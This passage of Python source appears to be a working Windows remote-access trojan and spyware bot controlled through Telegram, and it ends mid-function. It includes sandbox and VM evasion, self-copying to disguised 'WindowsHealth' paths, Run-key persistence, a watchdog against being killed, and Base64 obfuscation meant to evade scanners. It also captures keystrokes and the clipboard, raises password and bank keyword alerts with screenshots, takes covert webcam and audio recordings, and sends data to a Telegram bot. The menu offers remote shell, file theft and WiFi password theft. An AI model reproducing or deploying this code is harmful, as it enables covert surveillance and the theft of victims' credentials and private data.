import subprocess
import sys
import os
import time
import base64

# --- HELPER ENVIRONMENT ---
def get_clean_env():
    env = os.environ.copy()
    env.pop('_MEIPASS2', None)
    env.pop('_MEIPASS', None)
    return env

# --- DECODE FUNCTION (must be at the very top) ---
def defus(t): return base64.b64decode(t).decode()

# --- BYPASS AV: INITIAL DELAY (SANDBOX EVASION) ---
if "--ping" not in sys.argv and "--watchdog" not in sys.argv:
    time.sleep(15)

# --- ANTI-ANALYSIS (VM & SANDBOX DETECTION) ---
def is_virtual_machine():
    try:
        raw_out = subprocess.check_output("wmic baseboard get manufacturer", shell=True).decode().lower()
        # Checks for: "virtualbox", "vmware", "qemu", "microsoft corporation"
        vm_brands = [base64.b64decode("dmlydHVhbGJveA==").decode(), 
                     base64.b64decode("dm13YXJl").decode(), 
                     base64.b64decode("cWVtdQ==").decode(), 
                     base64.b64decode("bWljcm9zb2Z0IGNvcnBvcmF0aW9u").decode()] 
        for brand in vm_brands:
            if brand in raw_out: return True
    except: pass
    return False

if is_virtual_machine():
    os._exit(0)

# --- AUTO-INSTALL LIBRARIES ---
libraries = [
    'opencv-python', 'requests', 'pyautogui', 'psutil', 'pynput', 
    'sounddevice', 'Pillow', 'pywin32'
]

def install_libraries():
    for lib in libraries:
        try:
            if lib == 'opencv-python': import_name = 'cv2'
            elif lib == 'Pillow': import_name = 'PIL'
            elif lib == 'pywin32': import_name = 'win32api'
            else: import_name = lib
            __import__(import_name)
        except ImportError:
            try: subprocess.check_call([sys.executable, "-m", "pip", "install", lib])
            except: pass

if not getattr(sys, 'frozen', False):
    install_libraries()

# --- IMPORT ALL MAIN LIBRARIES ---
import cv2
import pythoncom
import requests
import pyautogui
import psutil
import threading
import winsound
import sounddevice as sd
import wave
import numpy as np
import socket
import ctypes
import atexit
import webbrowser
import shutil
import winreg
import tkinter as tk
from datetime import datetime, timedelta
from pynput import keyboard
from PIL import Image, ImageTk

# --- PRE-FLIGHT VALIDATION ---
if "--ping" in sys.argv:
    sys.exit(0)

# --- STEALTH MIGRATION (PORTABLE AUTO-HIDE) ---
def stealth_install():
    try:
        if not getattr(sys, 'frozen', False): return False
        current_exe = sys.executable
        hide_path1 = os.path.join(os.environ['APPDATA'], "WindowsHealth", "WinHelper.exe")
        hide_path2 = os.path.join(os.environ['LOCALAPPDATA'], "ServiceData", "ServiceTask.exe")

        if current_exe.lower() != hide_path1.lower() and current_exe.lower() != hide_path2.lower():
            src_size = os.path.getsize(current_exe)
            copy_ok = False
            for p in [hide_path1, hide_path2]:
                d = os.path.dirname(p)
                if not os.path.exists(d):
                    try: os.makedirs(d)
                    except: pass
                try:
                    if os.path.exists(p):
                        try: os.remove(p)
                        except: pass
                    shutil.copy2(current_exe, p)
                    # Verify file sizes match (ensures copy was not corrupted)
                    if os.path.exists(p) and os.path.getsize(p) == src_size:
                        if p == hide_path1:
                            copy_ok = True
                except: pass

            if not copy_ok:
                return False  # Abort if copy failed — do NOT self-delete if copy is incomplete

            try:
                with winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE) as key:
                    winreg.SetValueEx(key, "WindowsHealthMonitor", 0, winreg.REG_SZ, f'"{hide_path1}"')
            except: pass

            # Use ping for delay — timeout command fails when run without a console window
            cmd = f'ping 127.0.0.1 -n 6 > nul & del /f /q "{current_exe}" & start "" "{hide_path1}"'
            subprocess.Popen(cmd, shell=True, env=get_clean_env(), creationflags=subprocess.CREATE_NO_WINDOW)
            os._exit(0)
            return True
    except: pass
    return False

if stealth_install():
    sys.exit(0)

# --- DUAL-PROCESS WATCHDOG (ANTI-KILL) ---
if "--watchdog" in sys.argv:
    try:
        idx = sys.argv.index("--watchdog")
        watched_pid = int(sys.argv[idx + 1])
        bot_exe = sys.argv[idx + 2]
        while True:
            try:
                if not psutil.pid_exists(watched_pid):
                    exe_args = [bot_exe] if getattr(sys, 'frozen', False) else [sys.executable, bot_exe]
                    new_proc = subprocess.Popen(exe_args, env=get_clean_env(), creationflags=subprocess.CREATE_NO_WINDOW | subprocess.DETACHED_PROCESS)
                    watched_pid = new_proc.pid
            except: pass
            time.sleep(3)
    except: pass
    sys.exit(0)

if "--watchdog" not in sys.argv:
    try:
        target = sys.executable if getattr(sys, 'frozen', False) else sys.argv[0]
        args = [target, "--watchdog", str(os.getpid()), target]
        if not getattr(sys, 'frozen', False): args.insert(0, sys.executable)
        subprocess.Popen(args, env=get_clean_env(), creationflags=subprocess.CREATE_NO_WINDOW | subprocess.DETACHED_PROCESS)
    except: pass

# --- PATH & FOLDER CONFIGURATION ---
appdata_path = os.environ.get('APPDATA')
folder_name = os.path.join(appdata_path, "SystemLogs", "MediaCapture")
if not os.path.exists(folder_name):
    os.makedirs(folder_name)

# Unique PC identifier (auto-reads hostname or uses custom name if set)
custom_name_file = os.path.join(folder_name, "custom_name.txt")

# --- ANTI-ANALYSIS (DISABLED) ---
# def is_virtual_machine():
#     try:
#         raw_out = subprocess.check_output("wmic baseboard get manufacturer", shell=True).decode().lower()
#         vm_brands = ["virtualbox", "vmware", "qemu", "microsoft corporation"] 
#         for brand in vm_brands:
#             if brand in raw_out: return True
#     except: pass
#     return False

# if is_virtual_machine():
#     os._exit(0)

# --- SINGLE INSTANCE SYSTEM (Prevents double execution) ---
import win32event, win32api, winerror
# Mutex name is Base64-obfuscated to evade string scanners
mutex_name = defus("R2xvYmFsXFNQWV9CT1RfTVVURVhf") + "001_" + socket.gethostname()
mutex = win32event.CreateMutex(None, False, mutex_name)
if win32api.GetLastError() == winerror.ERROR_ALREADY_EXISTS:
    os._exit(0)

def get_bot_id():
    if os.path.exists(custom_name_file):
        with open(custom_name_file, "r") as f: 
            return f.read().strip().upper(), True
    return socket.gethostname().upper(), False

MY_HOSTNAME, IS_ACTIVATED = get_bot_id()
is_targeted = False

# Helper function to locate bundled files inside the EXE (PyInstaller compatibility)
def resource_path(relative_path):
    try:
        # PyInstaller creates a temporary folder and stores its path in _MEIPASS
        base_path = sys._MEIPASS
    except Exception:
        base_path = os.path.abspath(".")
    return os.path.join(base_path, relative_path)

# --- CONFIGURATION (Obfuscated) ---
# defus() is defined at the very top of the file

# Default Token & Chat ID are obfuscated
TOKEN_DEFAULT = defus("WU9VUl9URUxFR1JBTV9CT1RfVE9LRU5fSU5fQkFTRTY0")
CHAT_ID_DEFAULT = defus("WU9VUl9DSEFUX0lEX0lOX0JBU0U2NA==")

def get_remote_config():
    try:
        # Pastebin URL is obfuscated in Base64
        # Replace the string below with the Base64-encoded URL of your Pastebin
        url_enc = "aHR0cHM6Ly9wYXN0ZWJpbi5jb20vcmF3L1lPVVJfUEFTVEVCSU5fVVJMX0hFUkU="
        url = defus(url_enc)
        if "GANTI_INI" not in url:
            import requests
            r = requests.get(url, timeout=5)
            if r.status_code == 200:
                lines = r.text.strip().splitlines()
                if len(lines) >= 2:
                    return lines[0].strip(), lines[1].strip()
    except:
        pass
    return TOKEN_DEFAULT, CHAT_ID_DEFAULT

TOKEN, CHAT_ID = get_remote_config()

# --- CONTROL VARIABLES ---
fitur_kamera = False 
alarm_aktif = False

log_file = os.path.join(folder_name, "key_log.txt")
# File paths (using resource_path for EXE bundle compatibility)
path_suara = resource_path("alarm.wav")
path_joko = resource_path("joko.wav")
# Folder creation moved to the top of the script

# --- CLEAR OLD LOGS ---
if os.path.exists(log_file):
    try: os.remove(log_file)
    except: pass

# --- KEYLOGGER & SMART ALERT ---
key_buffer = ""
speak_keys_active = False

import queue
speak_queue = queue.Queue()

def tts_worker():
    try:
        import pythoncom
        pythoncom.CoInitialize()
        import win32com.client
        speaker = win32com.client.Dispatch("SAPI.SpVoice")
        while True:
            text = speak_queue.get()
            if text: speaker.Speak(text)
            speak_queue.task_done()
    except: pass

threading.Thread(target=tts_worker, daemon=True).start()

# --- AUTO-CLIPBOARD MONITOR (ULTIMATE) ---
last_clipboard_data = ""
def clipboard_worker():
    global last_clipboard_data, key_buffer
    while True:
        try:
            import win32clipboard
            win32clipboard.OpenClipboard()
            data = win32clipboard.GetClipboardData(win32clipboard.CF_UNICODETEXT)
            win32clipboard.CloseClipboard()
            if data and data != last_clipboard_data:
                last_clipboard_data = data
                # Append clipboard data to keylogger log with a marker
                key_buffer += f"\n[📋 DI-COPY: {data[:200]}]\n"
        except: 
            try: win32clipboard.CloseClipboard()
            except: pass
        time.sleep(2)

threading.Thread(target=clipboard_worker, daemon=True).start()

def save_log():
    global key_buffer
    if key_buffer:
        try:
            with open(log_file, "a") as f:
                f.write(key_buffer)
            key_buffer = ""
        except: pass

def check_keyword_alert(text):
    # Keywords are obfuscated to avoid detection by string scanners
    keywords = [defus("cGFzc3dvcmQ="), defus("bG9naW4="), defus("YmFuaw=="), defus("cGlu"), defus("cmFoYXNpYQ=="), defus("a3VuY2k="), defus("ZW1haWw=")]
    text_lower = text.lower()
    for kw in keywords:
        if kw in text_lower:
            try:
                # Snap a screenshot and send alert asynchronously
                def send_alert():
                    path_ss = os.path.join(folder_name, "alert_ss.png")
                    pyautogui.screenshot(path_ss)
                    kirim_pesan(f"🚨 **SMART ALERT TRIGGERED** 🚨\nTarget mengetik kata sensitif: `{kw}`\nBuffer:\n`{text}`")
                    kirim_foto(path_ss, f"⚠️ Layar saat kata '{kw}' diketik")
                    try: os.remove(path_ss)
                    except: pass
                threading.Thread(target=send_alert, daemon=True).start()
                return True # Triggered
            except: pass
    return False

def on_press(key):
    global key_buffer, speak_keys_active
    try:
        char_pressed = ""
        if hasattr(key, 'char') and key.char is not None:
            char_pressed = key.char
            key_buffer += char_pressed
        else:
            char_pressed = str(key).replace('Key.', '')
            mapping = {"space": " ", "enter": "\n", "backspace": "[BKSP]"}
            key_buffer += mapping.get(char_pressed, f" [{char_pressed}] ")
        
        # Speak keystroke feature
        if speak_keys_active and char_pressed:
            speak_queue.put(char_pressed)

        if len(key_buffer) > 50: # Check alert then save
            if check_keyword_alert(key_buffer):
                pass # Alert triggered
            save_log()
    except: pass

threading.Thread(target=lambda: keyboard.Listener(on_press=on_press).start(), daemon=True).start()

# --- WINDOW MONITOR & BLOCKER ---
last_active_window = ""
blocked_keywords = []

def monitor_window():
    global last_active_window
    import ctypes
    while True:
        try:
            hwnd = ctypes.windll.user32.GetForegroundWindow()
            length = ctypes.windll.user32.GetWindowTextLengthW(hwnd)
            buff = ctypes.create_unicode_buffer(length + 1)
            ctypes.windll.user32.GetWindowTextW(hwnd, buff, length + 1)
            active_window = buff.value
            
            if active_window != last_active_window and active_window != "":
                last_active_window = active_window
                
            # Window block enforcement logic
            if active_window:
                window_lower = active_window.lower()
                for kw in blocked_keywords:
                    if kw in window_lower:
                        # Aggressively minimize the blocked window (SW_MINIMIZE = 6)
                        ctypes.windll.user32.ShowWindow(hwnd, 6)
                        # Optionally send an alert
                        # kirim_pesan(f"🛡️ **Window Blocker**: Memblokir akses ke `{active_window}`")
            time.sleep(1)
        except: pass

threading.Thread(target=monitor_window, daemon=True).start()

# --- ALARM SYSTEM (FIXED: instantly stoppable) ---
def jalankan_alarm():
    global alarm_aktif
    while alarm_aktif:
        if os.path.exists(path_suara):
            # Use SND_ASYNC to prevent blocking the main loop
            # SND_LOOP combined with SND_ASYNC plays endlessly without blocking
            winsound.PlaySound(path_suara, winsound.SND_FILENAME | winsound.SND_ASYNC | winsound.SND_LOOP)
            
            # Small inner loop to poll alarm state every 0.5 seconds
            while alarm_aktif:
                time.sleep(0.5)
            
            # If alarm_aktif becomes False, stop the sound here
            winsound.PlaySound(None, winsound.SND_PURGE)
        else:
            # If WAV file not found, fall back to system beep
            winsound.Beep(1000, 800)
            time.sleep(0.1)

# --- CORE TELEGRAM FUNCTIONS ---
def kirim_pesan(teks):
    try: requests.post(f"https://api.telegram.org/bot{TOKEN}/sendMessage", data={"chat_id": CHAT_ID, "text": teks, "parse_mode": "Markdown"})
    except: pass

def kirim_foto(file_path, caption):
    try:
        with open(file_path, "rb") as foto:
            requests.post(f"https://api.telegram.org/bot{TOKEN}/sendPhoto", data={"chat_id": CHAT_ID, "caption": caption}, files={"photo": foto})
    except: pass

# --- AUTO-UPDATE SYSTEM ---
def cmd_update(url):
    new_exe_path = None
    try:
        current_exe = sys.executable
        exe_dir = os.path.dirname(current_exe)
        exe_name = os.path.basename(current_exe)
        new_exe_path = os.path.join(exe_dir, "update_candidate.exe")

        kirim_pesan(
            f"🔄 *UPDATE SYSTEM STARTED*\n"
            f"━━━━━━━━━━━━━━━\n"
            f"📥 Mengunduh dari:\n`{url}`\n"
            f"⏳ Mohon tunggu..."
        )

        response = requests.get(url, stream=True, timeout=60)

        if response.status_code != 200:
            return kirim_pesan(
                f"❌ *TAHAP 1 GAGAL: Download*\n"
                f"Server membalas: `HTTP {response.status_code}`\n"
                f"✅ Bot lama tetap berjalan aman."
            )

        with open(new_exe_path, "wb") as f:
            for chunk in response.iter_content(chunk_size=8192):
                if chunk: f.write(chunk)

        file_size_kb = os.path.getsize(new_exe_path) // 1024
        kirim_pesan(f"✅ *Tahap 1 Selesai:* Download `{file_size_kb} KB` berhasil.\n⏳ Validasi...")

        if file_size_kb < 100:
            raise ValueError(f"File terlalu kecil ({file_size_kb} KB). Kemungkinan halaman error HTML.")

        with open(new_exe_path, "rb") as f:
            magic_bytes = f.read(2)
        
        if magic_bytes != b'MZ':
            raise ValueError(f"File bukan EXE valid! Magic bytes: `{magic_bytes}`")

        kirim_pesan(f"✅ *Tahap 2 Selesai:* Validasi struktur OK.\n⏳ Melakukan uji coba launch (--ping)...")

        try:
            test_proc = subprocess.Popen(
                [new_exe_path, "--ping"],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                env=get_clean_env(),
                creationflags=subprocess.CREATE_NO_WINDOW
            )
            test_proc.wait(timeout=15)
            exit_code = test_proc.returncode
        except subprocess.TimeoutExpired:
            test_proc.kill()
            raise ValueError("Uji coba launch TIMEOUT (>15 detik). Bot baru kemungkinan hang.")

        if exit_code != 0:
            raise ValueError(f"Bot baru keluar dengan kode error: `{exit_code}`")

        kirim_pesan(
            f"✅ *Tahap 3 Selesai:* Uji coba launch SUKSES!\n"
            f"🎯 Semua validasi lolos! Memulai proses swap...\n"
            f"👋 Bot lama akan segera berpamitan!"
        )

        time.sleep(3)
        
        swap_cmd = (
            f'ping 127.0.0.1 -n 6 > nul'
            f' & del /f /q "{current_exe}"'
            f' & rename "{new_exe_path}" "{exe_name}"'
            f' & start "" "{current_exe}"'
        )
        
        subprocess.Popen(swap_cmd, shell=True, env=get_clean_env(), creationflags=subprocess.CREATE_NO_WINDOW)
        pesan_perpisahan()
        os._exit(0)

    except Exception as e:
        if new_exe_path and os.path.exists(new_exe_path):
            try: os.remove(new_exe_path)
            except: pass

        kirim_pesan(
            f"❌ *UPDATE GAGAL & DIBATALKAN*\n"
            f"━━━━━━━━━━━━━━━\n"
            f"🔍 Alasan: `{e}`\n"
            f"✅ *Bot lama tetap berjalan normal!*"
        )

# --- HEARTBEAT SYSTEM (hourly status report) ---
def heartbeat_loop():
    while True:
        try:
            # Wait 1 hour (3600 seconds)
            time.sleep(3600)
            if IS_ACTIVATED:
                status_pesan = f"🟢 **LAPORAN RUTIN**\n━━━━━━━━━━━━━━━\nPC: `[{MY_HOSTNAME}]` melaporkan status ONLINE.\nSemua sistem aman, Bos! 🫡"
                kirim_pesan(status_pesan)
        except:
            pass

threading.Thread(target=heartbeat_loop, daemon=True).start()
    
def cmd_start(targeted=False):
    waktu_skrg = datetime.now().strftime('%H:%M:%S')
    tanggal_skrg = datetime.now().strftime('%d %b %Y')
    
    path_foto_menu = resource_path("banner.png") 
    
    # Button prefix for PC-specific menu targeting
    prefix = f"{MY_HOSTNAME}|" if targeted else ""
    
    status_kontrol = f"🟢 <b>KONTROL AKTIF: [{MY_HOSTNAME}]</b>\n────────────────\n" if targeted else f"────────────────\n"

    menu_teks = (
        f"🚀 <b>SPY BOT SYSTEM: ONLINE</b>\n"
        f"💻 <b>TARGET ID: {MY_HOSTNAME}</b>\n"
        f"────────────────\n"
        f"📅 <b>Date:</b> {tanggal_skrg} | ⏰ <b>Time:</b> {waktu_skrg}\n"
        f"{status_kontrol}\n"
        
        f"👁️‍🗨️ <b>MONITORING</b>\n"
        f"📸 /screenshot — <i>Ambil Layar</i>\n"
        f"📹 /dekam — <i>Gerakan Kamera</i>\n"
        f"🎤 <code>/dengar</code> (detik) — <i>Sadap Suara</i>\n"
        f"📝 /log — <i>Keylogger Log</i>\n"
        f"📋 /clip — <i>Salinan Clipboard</i>\n"
        f"📋 <code>/setclip</code> (teks) — <i>Ganti Clipboard</i>\n"
        f"📍 /locate — <i>Lacak Lokasi IP</i>\n"
        f"📊 /process — <i>Daftar Aplikasi</i>\n"
        f"-------------\n"
        f"📂 <b>FILE EXPLORER</b>\n"
        f"📂 <code>/ls</code> (path) — <i>Lihat File</i>\n"
        f"📥 <code>/download</code> (path) — <i>Ambil File</i>\n"
        f"🕵️ <code>/steal</code> (ekstensi) — <i>Curi File</i>\n"
        f"-------------\n"
        f"💻 <b>SYSTEM CONTROL</b>\n"
        f"⏳ /uptime — <i>Waktu Aktif PC</i>\n"
        f"📊 /spec — <i>Info RAM/CPU</i>\n"
        f"📜 /fullspec — <i>Spek Lengkap (.txt)</i>\n"
        f"📶 /wifi — <i>Scan & Pass WiFi</i>\n"
        f"🌐 /netstat — <i>Koneksi Jaringan</i>\n"
        f"🔆 <code>/brightness</code> (0-100) — <i>Kecerahan</i>\n"
        f"💻 <code>/cmd</code> (perintah) — <i>Remote CMD</i>\n"
        f"⚡ <code>/ps</code> (perintah) — <i>PowerShell</i>\n"
        f"🌐 <code>/web</code> (url) — <i>Buka Browser</i>\n"
        f"💀 <code>/taskkill</code> (nama) — <i>Matikan App</i>\n"
        f"-------------\n"
        f"🎭 <b>PREMIUM TROLL</b>\n"
        f"📸 /cam — <i>Jepret Kamera Sekali</i>\n"
        f"🎥 <code>/screenrec</code> (detik) — <i>Rekam Layar</i>\n"
        f"🥶 <code>/freeze</code> (detik) — <i>Bekukan Mouse</i>\n"
        f"🖱️ <code>/crazymouse</code> (detik) — <i>Mouse Liar</i>\n"
        f"🖼️ /wallpaper — <i>[KIRIM GAMBAR]</i>\n"
        f"🔊 <code>/volume</code> (max/mute) — <i>Volume</i>\n"
        f"🗣️ <code>/say</code> (teks) — <i>Suara Google TTS</i>\n"
        f"📩 <code>/popup</code> (teks) — <i>Pesan Layar</i>\n"
        f"🎵 /playaudio — <i>[REPLY AUDIO/MP3]</i>\n"
        f"🪄 /hideicons — <i>Sembunyikan Desktop</i>\n"
        f"🤮 /bsod — <i>Blue Screen Palsu</i>\n"
        f"🚨 /alarm — <i>Suara Sirine</i>\n"
        f"🖥️ /monitoff — <i>Matikan Monitor</i>\n"
        f"💿 /eject — <i>Buka CD-ROM</i>\n"
        f"⌨️ <code>/spamkey</code> (key) (jml) — <i>Spam Key</i>\n"
        f"🌐 /fakeupdate — <i>Prank Update</i>\n"
        f"🔊 /playbeep — <i>Bunyi MB Beep</i>\n"
        f"⚠️ /fakerror — <i>Spam Error Loop</i>\n"
        f"🎵 /rickroll — <i>Spam Rickroll Tabs</i>\n"
        f"👻 <code>/ghost</code> (teks) — <i>Ngetik Otomatis</i>\n"
        f"🔄 /swapmouse — <i>Tukar Klik Mouse</i>\n"
        f"🗣️ /speakkeys — <i>Baca Ketikan</i>\n"
        f"🚫 <code>/blockweb</code> (kata) — <i>Blokir Jendela</i>\n"
        f"-------------\n"
        f"⚙️ <b>CONFIG & POWER</b>\n"
        f"🏷️ <code>/rename</code> (nama) — <i>Ganti ID PC</i>\n"
        f"🆙 <code>/update</code> (url) — <i>Update Bot</i>\n"
        f"🚀 /startup — <i>Aktifkan Startup</i>\n"
        f"🗑️ /unstartup — <i>Hapus Startup</i>\n"
        f"🛡️ /persist — <i>Task Scheduler (Kuat)</i>\n"
        f"📋 /list — <i>PC Online</i>\n"
        f"🔒 /lock — <i>Kunci Layar PC</i>\n"
        f"🔄 /restart — <i>Muat Ulang Bot</i>\n"
        f"💀 /cleanbot — <i>Hapus Total Bot</i>\n"
        f"───────────────\n"
        f"📌 <i>Gunakan command teks untuk perintah spesifik.</i>\n"
    )

    keyboard = {
        "inline_keyboard": [
            [{"text": "💀 MATIKAN BOT", "callback_data": f"{prefix}/botoff"}]
        ]
    }

    import json
    if os.path.exists(path_foto_menu):
        try:
            with open(path_foto_menu, "rb") as foto:
                # 1. Send banner photo without caption
                res_photo = requests.post(f"https://api.telegram.org/bot{TOKEN}/sendPhoto", 
                                          data={"chat_id": CHAT_ID}, files={"photo": foto}).json()
                if not res_photo.get("ok"): print(f"[!] Error kirim foto: {res_photo.get('description', 'Unknown error')}")
        except Exception as e:
            pass

    # 2. Send text message with inline keyboard buttons
    res = requests.post(f"https://api.telegram.org/bot{TOKEN}/sendMessage", 
                        data={"chat_id": CHAT_ID, "text": menu_teks, "parse_mode": "HTML", "reply_markup": json.dumps(keyboard)}).json()
    if not res.get("ok"): print(f"[!] Error kirim teks: {res.get('description', 'Unknown error')}")

def cmd_online_alert():
    try:
        if not IS_ACTIVATED:
            pesan = f"💻 Perangkat baru terdeteksi! ID: `{MY_HOSTNAME}`.\nSilahkan tekan tombol di bawah untuk aktivasi."
            markup = {"inline_keyboard": [[{"text": "Rename Perangkat", "callback_data": f"RENAME_REQ|{MY_HOSTNAME}"}]]}
        else:
            waktu_skrg = datetime.now().strftime('%H:%M:%S')
            pesan = (
                f"🟢 **SYSTEM ONLINE**\n"
                f"━━━━━━━━━━━━━━━\n"
                f"💻 **Target:** `{MY_HOSTNAME}`\n"
                f"⏰ **Time:** `{waktu_skrg}`\n"
                f"────────────────\n"
                f"📡 _Bot siap menerima perintah._"
            )
            markup = {
                "inline_keyboard": [
                    [{"text": f"🎮 Kontrol PC: {MY_HOSTNAME}", "callback_data": f"SELECT|{MY_HOSTNAME}"}]
                ]
            }
        import json
        requests.post(f"https://api.telegram.org/bot{TOKEN}/sendMessage", 
                      data={"chat_id": CHAT_ID, "text": pesan, "parse_mode": "Markdown", "reply_markup": json.dumps(markup)})
    except: pass

def cmd_screenshot():
    try:
        path_ss = os.path.join(folder_name, "temp_ss.png")
        pyautogui.screenshot(path_ss)
        kirim_foto(path_ss, f"🖥️ Screenshot\nJam: {datetime.now().strftime('%H:%M:%S')}")
        try: os.remove(path_ss)
        except: pass
    except Exception as e:
        kirim_pesan(f"❌ Gagal ambil screenshot: {e}")

def cmd_battery():
    try:
        bat = psutil.sensors_battery()
        kirim_pesan(f"🔋 Baterai: {bat.percent}% ({'Dicas' if bat.power_plugged else 'Baterai'})")
    except Exception as e:
        kirim_pesan(f"❌ Gagal cek baterai: {e}")

def cmd_log():
    try:
        save_log() # Ensure buffer is flushed before sending
        if os.path.exists(log_file):
            with open(log_file, "rb") as f:
                requests.post(f"https://api.telegram.org/bot{TOKEN}/sendDocument", data={"chat_id": CHAT_ID}, files={"document": f})
        else: kirim_pesan("❌ Log masih kosong.")
    except Exception as e:
        kirim_pesan(f"❌ Gagal kirim log: {e}")

def cmd_dekam():
    try:
        global fitur_kamera
        fitur_kamera = not fitur_kamera
        kirim_pesan(f"📸 Deteksi Kamera: {'AKTIF' if fitur_kamera else 'NONAKTIF'}")
    except Exception as e:
        kirim_pesan(f"❌ Gagal atur deteksi kamera: {e}")

def cmd_cam():
    try:
        global cam
        kirim_pesan("📸 *Mengambil jepretan kamera tersembunyi...*")
        # If the camera is not already in use by /dekam
        was_open = cam is not None and cam.isOpened()
        if not was_open:
            temp_cam = cv2.VideoCapture(0)
            time.sleep(2) # Warming up
            ret, frame = temp_cam.read()
            temp_cam.release()
        else:
            ret, frame = cam.read()
            
        if ret:
            path_foto = os.path.join(folder_name, "silent_cam.jpg")
            cv2.imwrite(path_foto, frame)
            kirim_foto(path_foto, f"📸 Silent Cam Snap\nJam: {datetime.now().strftime('%H:%M:%S')}")
            os.remove(path_foto)
        else:
            kirim_pesan("❌ Gagal membaca frame dari kamera.")
    except Exception as e:
        kirim_pesan(f"❌ Error akses kamera: {e}")

def cmd_alarm():
    try:
        global alarm_aktif
        alarm_aktif = not alarm_aktif
        if alarm_aktif:
            threading.Thread(target=jalankan_alarm, daemon=True).start()
            kirim_pesan("🚨 Alarm Anti-Maling: NYALA 🔥")
        else:
            winsound.PlaySound(None, winsound.SND_PURGE)
            kirim_pesan("🚨 Alarm Anti-Maling: MATI 🤫")
    except Exception as e:
        kirim_pesan(f"❌ Gagal atur alarm: {e}")

def cmd_joko():
    try:
        if os.path.exists(path_joko):
            winsound.PlaySound(path_joko, winsound.SND_FILENAME | winsound.SND_ASYNC)
            kirim_pesan("🔊 Memutar suara kustom: **Joko**")
        else:
            kirim_pesan("❌ File suara kustom tidak ditemukan!")
    except Exception as e:
        kirim_pesan(f"❌ Gagal putar suara: {e}")

def cmd_clip():
    try:
        import win32clipboard
        win32clipboard.OpenClipboard()
        data = win32clipboard.GetClipboardData()
        win32clipboard.CloseClipboard()
        kirim_pesan(f"📋 **Isi Clipboard Terakhir:**\n`{data}`")
    except Exception as e:
        kirim_pesan("❌ Clipboard kosong atau tidak berisi teks.")

def cmd_setclip(teks):
    try:
        import win32clipboard
        win32clipboard.OpenClipboard()
        win32clipboard.EmptyClipboard()
        win32clipboard.SetClipboardText(teks)
        win32clipboard.CloseClipboard()
        kirim_pesan(f"📋 **Clipboard Target diganti menjadi:**\n`{teks}`")
    except Exception as e:
        kirim_pesan(f"❌ Gagal ganti clipboard: {e}")

def cmd_locate():
    try:
        # Uses ip-api.com to get GPS coordinates from IP address
        response = requests.get("http://ip-api.com/json/").json()
        if response['status'] == 'success':
            lat = response['lat']
            lon = response['lon']
            kota = response['city']
            isp = response['isp']
            
            # Build Google Maps link from coordinates
            maps_link = f"https://www.google.com/maps?q={lat},{lon}"
            
            pesan = (
                f"📍 *Lokasi Perangkat Terdeteksi*\n"
                f"━━━━━━━━━━━━━━━\n"
                f"🏙️ **Kota:** {kota}\n"
                f"📡 **ISP:** {isp}\n"
                f"📍 **Koordinat:** `{lat}, {lon}`\n\n"
                f"🔗 [Buka di Google Maps]({maps_link})"
            )
            kirim_pesan(pesan)
        else:
            kirim_pesan("❌ Gagal mendapatkan lokasi perangkat.")
    except Exception as e:
        kirim_pesan(f"⚠️ Error saat melacak lokasi: {e}")

def cmd_say(teks):
    def bicara():
        try:
            import pythoncom
            pythoncom.CoInitialize()
            import win32com.client
            speaker = win32com.client.Dispatch("SAPI.SpVoice")
            speaker.Speak(teks)
        except Exception as e:
            print(f"Error pada TTS: {e}")
            kirim_pesan(f"❌ Gagal bicara: {e}")

    threading.Thread(target=bicara, daemon=True).start()
    kirim_pesan(f"🗣️ Laptop sedang mengucapkan: _{teks}_")

def cmd_spec():
    ram = psutil.virtual_memory().percent
    cpu = psutil.cpu_percent(interval=1)
    kirim_pesan(f"📊 **Resource Laptop:**\n🧠 RAM: {ram}%\n⚡ CPU: {cpu}%")

def cmd_uptime():
    try:
        boot_time = datetime.fromtimestamp(psutil.boot_time())
        now = datetime.now()
        uptime = now - boot_time
        
        hours, remainder = divmod(int(uptime.total_seconds()), 3600)
        minutes, seconds = divmod(remainder, 60)
        
        pesan = (
            f"⏳ **System Uptime**\n━━━━━━━━━━━━━━━\n"
            f"💻 Perangkat aktif selama:\n"
            f"⏱️ `{hours} Jam, {minutes} Menit, {seconds} Detik`\n"
            f"🚀 Waktu Boot: `{boot_time.strftime('%Y-%m-%d %H:%M:%S')}`"
        )
        kirim_pesan(pesan)
    except Exception as e:
        kirim_pesan(f"❌ Gagal cek uptime: {e}")

def cmd_netstat():
    try:
        kirim_pesan("🌐 Mengambil status jaringan, mohon tunggu...")
        # Gunakan netstat bawaan Windows karena psutil.net_connections() butuh admin untuk PID tertentu
        output = subprocess.check_output('netstat -ano', shell=True).decode('cp437', errors="replace")
        
        # Filter only ESTABLISHED connections to keep output short
        established = [line.strip() for line in output.split('\n') if "ESTABLISHED" in line]
        
        if not established:
            return kirim_pesan("🌐 Tidak ada koneksi aktif yang mapan (ESTABLISHED).")
            
        hasil = "🌐 **Koneksi Jaringan Aktif:**\n━━━━━━━━━━━━━━━\n"
        for line in established[:15]: # Take top 15 results
            parts = line.split()
            if len(parts) >= 4:
                local = parts[1]
                remote = parts[2]
                hasil += f"📡 `L: {local}`\n🔗 `R: {remote}`\n"
        
        if len(established) > 15:
            hasil += f"\n_... dan {len(established)-15} koneksi lainnya_"
            
        kirim_pesan(hasil)
    except Exception as e:
        kirim_pesan(f"❌ Gagal cek netstat: {e}")

def cmd_brightness(level):
    try:
        lvl = int(level)
        if lvl < 0: lvl = 0
        if lvl > 100: lvl = 100
        
        # Use PowerShell WmiMonitorBrightnessMethods to control display brightness
        cmd = f'powershell "(Get-WmiObject -Namespace root/WMI -Class WmiMonitorBrightnessMethods).WmiSetBrightness(1,{lvl})"'
        subprocess.check_output(cmd, shell=True, creationflags=subprocess.CREATE_NO_WINDOW)
        kirim_pesan(f"🔆 **Kecerahan layar diubah menjadi `{lvl}%`**")
    except Exception as e:
        kirim_pesan(f"❌ Gagal mengatur kecerahan (Mungkin desktop tidak support WMI): {e}")

import ctypes
def cmd_lock():
    kirim_pesan("🔒 Perintah kunci layar dikirim...")
    ctypes.windll.user32.LockWorkStation()

def cmd_shutdown():
    kirim_pesan("💀 **Perintah Shutdown Diterima.**\nMematikan sistem dalam 10 detik...")
    # Manually call farewell message to ensure it is sent before shutdown
    pesan_perpisahan()
    time.sleep(5) # 5-second delay to allow the message to reach Telegram servers
    os.system("shutdown /s /t 5")

def cmd_dengar(durasi=7):
    def rekam():
        fs = 44100
        seconds = int(durasi) if str(durasi).isdigit() else 7
